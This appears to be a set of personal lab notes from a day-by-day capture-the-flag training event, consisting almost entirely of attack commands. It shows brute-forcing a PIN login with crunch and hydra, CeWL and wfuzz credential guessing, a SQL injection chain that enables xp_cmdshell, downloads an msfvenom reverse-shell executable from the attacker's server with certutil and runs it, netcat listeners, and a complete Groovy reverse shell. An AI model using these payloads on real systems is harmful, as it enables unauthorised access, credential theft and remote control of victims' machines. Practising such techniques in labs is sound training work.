# **Day 3 - Hydra and Crunch**

```
crunch 3 3 0123456789ABCDEF -o 3digits.txt  --> to create password list

hydra -l '' -P 3digits.txt -f -v MACHINE_IP http-post-form  "/login.php:pin=^PASS^:Access denied" -s 8000 --> use password list
```

# **Day 4 - CewL**
CeWL (pronounced "cool") is a custom word list generator tool that spiders websites to create word lists based on the site's content.
```
cewl -d 2 -m 5 -w passwords.txt http://MACHINE_IP --with-numbers
```
```
cewl -d 0 -m 5 -w usernames.txt http://MACHINE_IP/team.php --lowercase
```

```
wfuzz -c -z file,usernames.txt -z file,passwords.txt --hs "Please enter the correct credentials" -u http://MACHINE_IP/login.php -d "username=FUZZ&password=FUZ2Z"
```

# **DAY 10 - SQL Injection Penetration**


1. Inject in URL to enable execution of windows shell command
```
'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; --

``` 

2. Generate an MSFvenom Payload
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=YOUR.IP.ADDRESS.HERE LPORT=4444 -f exe -o reverse.exe
```


3. Start a Python HTTP Server
```
python3 -m http.server 8000
```

4. SQL Command to input after question mark
```
'; EXEC xp_cmdshell 'certutil -urlcache -f http://YOUR.IP.ADDRESS.HERE:8000/reverse.exe C:\Windows\Temp\reverse.exe'; --
```

5. Start a netcat Listener
```
nc -lnvp 4444
```

6. SQL Command to connect to server
```
?age='; EXEC xp_cmdshell 'C:\Windows\Temp\reverse.exe'; --
```


# **DAY 11 - Active Directory**

 `msDS-KeyCredentialLink` stores the public key of any user in AD.

# **DAY 12**

Groovy Reverse Shell:
```
String host="attacking machine IP here"; int port=6996; String cmd="/bin/bash"; Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

Open listening port:
```
nc -nvlp 6996
```

